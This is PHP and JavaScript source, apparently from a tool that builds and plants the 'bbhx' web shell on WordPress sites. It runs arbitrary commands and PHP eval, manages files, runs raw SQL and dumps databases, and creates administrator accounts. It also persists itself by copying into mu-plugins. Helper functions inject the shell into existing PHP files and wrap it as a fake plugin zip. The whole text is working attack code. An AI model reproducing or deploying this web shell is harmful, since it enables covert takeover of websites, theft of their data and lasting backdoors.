function join(d,n){d=String(d||'');var s=d.indexOf('\\')>=0?'\\':'/';if(d.slice(-1)==='/'||d.slice(-1)==='\\')return d+n;return d+s+n}
function parentOf(d){d=String(d||'');if(d==='/'||d==='')return '';var i=Math.max(d.lastIndexOf('/'),d.lastIndexOf('\\'));if(i<=0)return d.slice(0,1);var p=d.slice(0,i);if(/^[A-Za-z]:$/.test(p))return p+'\\';return p}
function loadDir(d){var u=U('ls')+(d?'&d='+encodeURIComponent(d):'');jget(u).then(function(j){if(!j.ok){$('fstat').innerHTML='<span class="err">'+esc(j.error)+'</span>';return}cur=j.dir;$('fpath').value=j.dir;$('fstat').textContent='parent: '+(j.parent||'-');var h='';for(var i=0;i<j.items.length;i++){var it=j.items[i];h+='<tr data-p="'+esc(it.path)+'" data-t="'+it.type+'"><td class="'+(it.type==='dir'?'dir':'f')+'">'+esc(it.name)+(it.type==='dir'?'/':'')+'</td><td class="sz">'+(it.type==='dir'?'':size(it.size))+'</td><td class="sz">'+esc(dt(it.mtime))+'</td><td class="sz">'+esc(it.perm)+'</td><td class="sz"><a href="'+U('download')+'&f='+encodeURIComponent(it.path)+'">dl</a>'+(it.type==='dir'?'':' <a href="#" data-act="rm">rm</a>')+'</td></tr>'}$('ftbody').innerHTML=h})}
$('ftbody').onclick=function(e){var el=e.target;var tr=el.closest?el.closest('tr'):null;if(!tr)return;var path=tr.getAttribute('data-p');var type=tr.getAttribute('data-t');if(el.getAttribute('data-act')==='rm'){e.preventDefault();if(confirm('Hapus '+path+' ?'))fetch(U('rm')+'&f='+encodeURIComponent(path)).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)});return}if(type==='dir')loadDir(path);else if(el.tagName!=='A')openFile(path)};
var editPath='';
function openFile(p){fetch(U('read')+'&f='+encodeURIComponent(p)).then(function(r){return r.text()}).then(function(t){editPath=p;$('ename').textContent=p;$('etext').value=t;$('editor').style.display='block';$('etext').focus()})}
$('esave').onclick=function(){if(!editPath)return;fetch(U('write')+'&f='+encodeURIComponent(editPath),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({d:btoa(unescape(encodeURIComponent($('etext').value)))})}).then(function(r){return r.json()}).then(function(j){alert(j.ok?'saved '+j.bytes+' bytes':'ERR '+j.error);if(j.ok)loadDir(cur)})};
$('eclose').onclick=function(){$('editor').style.display='none'};
$('fupbtn').onclick=function(){$('ffile').click()};
$('ffile').onchange=function(){if(!this.files.length)return;var fd=new FormData();fd.append('file',this.files[0]);fetch(U('upload')+'&d='+encodeURIComponent(cur),{method:'POST',body:fd}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);else loadDir(cur);$('ffile').value=''})};
$('fmkdir').onclick=function(){var n=prompt('Nama folder baru:');if(!n)return;fetch(U('mkdir')+'&d='+encodeURIComponent(join(cur,n))).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)})};
$('fnew').onclick=function(){var n=prompt('Nama file baru:');if(!n)return;var p=join(cur,n);fetch(U('write')+'&f='+encodeURIComponent(p),{method:'POST',body:''}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur);openFile(p)})};
$('fgo').onclick=function(){loadDir($('fpath').value)};
$('fpath').onkeydown=function(e){if(e.key==='Enter')loadDir(this.value)};
$('fup').onclick=function(){var p=parentOf(cur);if(p)loadDir(p)};
$('fref').onclick=function(){loadDir(cur)};
function runDb(){var q=$('dbsql').value;if(!q)return;fetch(U('sql'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({q:q})}).then(function(r){return r.json()}).then(function(j){$('dbtable').style.display='none';if(!j.ok){$('dbout').textContent='ERROR: '+j.error;$('dbout').className='err';return}if(j.type==='exec'){$('dbout').textContent='OK: '+j.affected+' row(s) affected, insert_id='+j.insert_id;$('dbout').className='ok';return}$('dbout').textContent=j.count+' row(s)'+(j.truncated?' (dipotong 2000)':'');$('dbout').className='';var h='<tr>';for(var c=0;c<j.columns.length;c++)h+='<th>'+esc(j.columns[c])+'</th>';h+='</tr>';$('dbhead').innerHTML=h;var b='';for(var r=0;r<j.rows.length;r++){b+='<tr>';for(var k=0;k<j.rows[r].length;k++){b+='<td>'+esc(j.rows[r][k])+'</td>'}b+='</tr>'}$('dbbody').innerHTML=b;$('dbtable').style.display='block'})}
$('dbrun').onclick=runDb;$('dbsql').onkeydown=function(e){if(e.key==='Enter')runDb()};
$('prun').onclick=function(){var enc=btoa(unescape(encodeURIComponent($('pcode').value)));fetch(U('php'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:enc})}).then(function(r){return r.text()}).then(function(t){$('pout').textContent=t||'(kosong)'})};
function loadInfo(){jget(U('info')).then(function(j){if(!j.ok){$('iout').textContent='ERR '+j.error;return}$('iout').textContent=JSON.stringify(j.info,null,2);var i=j.info;$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')})}
$('iref').onclick=loadInfo;
$('ipersist').onclick=function(){fetch(U('persist')).then(function(r){return r.json()}).then(function(j){alert(j.ok?'persist OK:\n'+j.path+'\nURL: '+j.url:'ERR '+j.error)})};
$('iself').onclick=function(){if(!confirm('Hapus file shell ini?'))return;fetch(U('selfdestruct')+'&confirm=1').then(function(r){return r.json()}).then(function(j){alert(j.ok?'deleted':'ERR '+j.error)})};
jget(U('info')).then(function(j){if(j&&j.ok){var i=j.info;$('tcwd').value=i.cwd||'';$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')}}).catch(function(){});
loadDir('');
})();
</script>
</body></html>
HTML;
        exit;
    }
    if ($act === 'info') bbhx_s_json(['ok' => true, 'info' => bbhx_s_info()]);
    if ($act === 'ls') bbhx_s_json(bbhx_s_ls(bbhx_s_p('d')));
    if ($act === 'find') bbhx_s_json(bbhx_s_find(bbhx_s_p('d'), bbhx_s_p('q')));
    if ($act === 'read' || $act === 'download') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (!@is_file($f)) {
            if ($act === 'download') { if (!headers_sent()) { @http_response_code(404); @header('Content-Type: text/plain'); } echo 'not found: ' . $f; exit; }
            bbhx_s_json(['ok' => false, 'error' => 'bukan file: ' . $f], 404);
        }
        $sz = @filesize($f);
        if ($act === 'download') {
            while (ob_get_level() > 0) { @ob_end_clean(); }
            if (!headers_sent()) {
                @header('Content-Type: application/octet-stream');
                @header('Content-Disposition: attachment; filename="' . str_replace('"', '', basename($f)) . '"');
                @header('Content-Length: ' . $sz);
            }
            @readfile($f);
            exit;
        }
        $max = 4 * 1024 * 1024;
        $data = @file_get_contents($f, false, null, 0, $max + 1);
        if ($data === false) bbhx_s_json(['ok' => false, 'error' => 'gagal baca file'], 500);
        $trunc = strlen($data) > $max;
        if ($trunc) $data = substr($data, 0, $max);
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo bbhx_s_p('b64') === '1' ? base64_encode($data) : $data;
        exit;
    }
    if ($act === 'write') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (isset($_GET['d']) || isset($_POST['d'])) {
            $data = base64_decode(str_replace([' ', "\n", "\r"], '', bbhx_s_p('d')));
            if ($data === false) $data = '';
        } else {
            $data = (string) @file_get_contents('php://input');
        }
        $dir = dirname($f);
        if (!@is_dir($dir)) @mkdir($dir, 0755, true);
        $n = @file_put_contents($f, $data);
        bbhx_s_json($n === false ? ['ok' => false, 'error' => 'gagal tulis: ' . $f] : ['ok' => true, 'path' => $f, 'bytes' => $n]);
    }
    if ($act === 'upload') {
        $dir = bbhx_s_abs(bbhx_s_p('d'));
        if (!@is_dir($dir)) bbhx_s_json(['ok' => false, 'error' => 'folder tujuan tidak ada: ' . $dir], 400);
        $file = null;
        if (!empty($_FILES)) { foreach ($_FILES as $fl) { if (is_array($fl['name'])) continue; $file = $fl; break; } }
        if (!$file || !isset($file['tmp_name']) || (int) $file['error'] !== 0 || !@is_uploaded_file($file['tmp_name'])) {
            bbhx_s_json(['ok' => false, 'error' => 'tidak ada file ter-upload (field multipart: file)'], 400);
        }
        $name = basename((string) $file['name']);
        $ov = bbhx_s_p('name');
        if ($ov !== '') $name = basename($ov);
        if ($name === '' || $name === '.' || $name === '..') $name = 'upload_' . bin2hex(random_bytes(4)) . '.bin';
        $dest = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $name;
        $ok = @move_uploaded_file($file['tmp_name'], $dest);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $dest, 'size' => @filesize($dest)] : ['ok' => false, 'error' => 'gagal pindah file ke ' . $dest], $ok ? 200 : 500);
    }
    if ($act === 'rm' || $act === 'delete') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        if (bbhx_s_p('r') === '1') $ok = bbhx_s_rrm($f);
        elseif (@is_dir($f)) $ok = @rmdir($f);
        else $ok = @unlink($f);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f] : ['ok' => false, 'error' => 'gagal hapus: ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'mkdir') {
        if (bbhx_s_p('d') === '') bbhx_s_json(['ok' => false, 'error' => 'd kosong'], 400);
        $d = bbhx_s_abs(bbhx_s_p('d'));
        $ok = @is_dir($d) || @mkdir($d, 0755, true);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $d] : ['ok' => false, 'error' => 'gagal mkdir: ' . $d], $ok ? 200 : 500);
    }
    if ($act === 'rename' || $act === 'mv') {
        if (bbhx_s_p('f') === '' || bbhx_s_p('t') === '') bbhx_s_json(['ok' => false, 'error' => 'f/t kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        $t = bbhx_s_abs(bbhx_s_p('t'));
        $ok = @rename($f, $t);
        bbhx_s_json($ok ? ['ok' => true, 'from' => $f, 'to' => $t] : ['ok' => false, 'error' => 'gagal rename: ' . $f . ' -> ' . $t], $ok ? 200 : 500);
    }
    if ($act === 'chmod') {
        if (bbhx_s_p('f') === '') bbhx_s_json(['ok' => false, 'error' => 'f kosong'], 400);
        $f = bbhx_s_abs(bbhx_s_p('f'));
        $m = bbhx_s_p('m', '0644');
        $ok = @chmod($f, intval($m, 8));
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f, 'mode' => $m] : ['ok' => false, 'error' => 'gagal chmod: ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'sql') bbhx_s_json(bbhx_s_sql(bbhx_s_p('q')));
    if ($act === 'dump') {
        $only = array_values(array_filter(array_map('trim', explode(',', bbhx_s_p('t')))));
        $r = bbhx_s_dump($only, bbhx_s_p('file') === '1');
        bbhx_s_json($r, 500);
    }
    if ($act === 'wpadmin') {
        $u = trim(bbhx_s_p('u')); $p = bbhx_s_p('p'); $e = trim(bbhx_s_p('e')); $role = trim(bbhx_s_p('role', 'administrator'));
        if ($u === '' || $p === '') bbhx_s_json(['ok' => false, 'error' => 'u dan p wajib'], 400);
        $r = bbhx_s_wpadmin($u, $p, $e, $role);
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'wpplugins') {
        $r = bbhx_s_wpplugins();
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 500);
    }
    if ($act === 'wpcli') {
        $r = bbhx_s_wpcli(bbhx_s_p('c'));
        bbhx_s_json($r, !empty($r['ok']) ? 200 : 400);
    }
    if ($act === 'php' || $act === 'eval') {
        $c = bbhx_s_p('c');
        $code = base64_decode($c, true);
        if ($code === false) $code = $c;
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        $err = '';
        ob_start();
        try { eval($code); } catch (Throwable $e) { $err = $e->getMessage(); }
        $o = (string) ob_get_clean();
        echo $o;
        if ($err !== '') echo ($o === '' ? '' : "\n") . '[bbhx] eval error: ' . $err;
        exit;
    }
    if ($act === 'persist') {
        $f = bbhx_s_p('f');
        if ($f === '') {
            $base = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
            if ($base === '') $base = dirname(BBHX_SELF);
            $f = $base . '/wp-content/mu-plugins/bbhx-persist.php';
        }
        $f = bbhx_s_abs($f);
        $dir = dirname($f);
        if (!@is_dir($dir)) @mkdir($dir, 0755, true);
        $data = @file_get_contents(BBHX_SELF);
        $ok = ($data !== false) && (@file_put_contents($f, $data) !== false);
        bbhx_s_json($ok ? ['ok' => true, 'path' => $f, 'url' => bbhx_s_url($f), 'bytes' => strlen((string) $data)] : ['ok' => false, 'error' => 'gagal persist ke ' . $f], $ok ? 200 : 500);
    }
    if ($act === 'selfdestruct') {
        if (bbhx_s_p('confirm') !== '1') bbhx_s_json(['ok' => false, 'error' => 'tambah &confirm=1 buat hapus file ini'], 400);
        $ok = @unlink(BBHX_SELF);
        bbhx_s_json($ok ? ['ok' => true, 'deleted' => BBHX_SELF] : ['ok' => false, 'error' => 'gagal hapus: ' . BBHX_SELF]);
    }
    if ($act === 'cmd') {
        $c = bbhx_s_p('c');
        if ($c === '') bbhx_s_json(['ok' => false, 'error' => 'c kosong'], 400);
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo bbhx_s_exec($c, bbhx_s_p('cwd'));
        exit;
    }
    if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
    echo bbhx_s_exec($raw, bbhx_s_p('cwd'));
    exit;
}
PHP;
    return str_replace('__BBHX_KEY__', str_replace(["'", '\\'], '', (string) $key), $code);
}

/** URL endpoint aksi shell v2/v3: <shell>?bbhx=<action>&k=v... (param kosong dilewati). */
function shell_url_action($shellUrl, $action, array $params = []) {
    $q = 'bbhx=' . urlencode((string) $action);
    foreach ($params as $k => $v) {
        if ($v === null || $v === '') continue;
        $q .= '&' . urlencode((string) $k) . '=' . urlencode((string) $v);
    }
    return $shellUrl . (has($shellUrl, '?') ? '&' : '?') . $q;
}

function editor_inline_snippet() {
    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1);
    return "\n" . $code;
}

/** sisipkan snippet setelah tag <?php pertama (biar tetap jalan walau ada guard ABSPATH / panggil fungsi WP) */
function inject_snippet($content) {
    $snippet = editor_inline_snippet();
    if (!preg_match('/<\?php\b/i', $content, $m, PREG_OFFSET_CAPTURE)) {
        return $content . "\n<?php" . $snippet . "\n?>\n";
    }
    $pos = $m[0][1] + strlen('<?php');
    $rest = substr($content, $pos);
    if (preg_match('/^\s*declare\s*\([^)]*\)\s*;/i', $rest, $dm)) $pos += strlen($dm[0]);
    return substr($content, 0, $pos) . $snippet . substr($content, $pos);
}

function editor_snippet() {
    return "\n\n" . shell_code();
}

function local_shell_file() {
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_shell.php';
    file_put_contents($f, shell_code());
    return $f;
}

function zip_store_manual($zipPath, array $files) {
    $local = ''; $central = ''; $offset = 0;
    foreach ($files as $f) {
        list($name, $data) = $f;
        $crc = sprintf('%08X', crc32($data));
        $len = strlen($data);
        $local .= "\x50\x4b\x03\x04"
            . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0)
            . $name . $data;
        $central .= "\x50\x4b\x01\x02"
            . pack('v', 20) . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', 0) . pack('V', $offset)
            . $name;
        $offset += 30 + strlen($name) + $len;
    }
    $eocd = "\x50\x4b\x05\x06"
        . pack('v', 0) . pack('v', 0) . pack('v', count($files)) . pack('v', count($files))
        . pack('V', strlen($central)) . pack('V', strlen($local)) . pack('v', 0);
    return file_put_contents($zipPath, $local . $central . $eocd) !== false;
}

function plugin_zip_file() {
    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1); // buang tag open (file plugin sudah punya)
    $main = "<?php\n/**\n * Plugin Name: BBHX Shell\n * Description: bbhx webshell (generated)\n * Version: 2.0\n * Author: bbhx\n */\n" . $code;
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin.zip';
    if (class_exists('ZipArchive')) {
        @unlink($zipPath);
        $tmpDir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin_src';
        @mkdir($tmpDir, 0777, true);
        file_put_contents($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', $main);
        $z = new ZipArchive();
        $z->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $z->addFile($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', 'bbhxshell/bbhxshell.php');
        $z->close();
    } else {
        zip_store_manual($zipPath, [['bbhxshell/bbhxshell.php', $main]]);
    }
    return $zipPath;
}
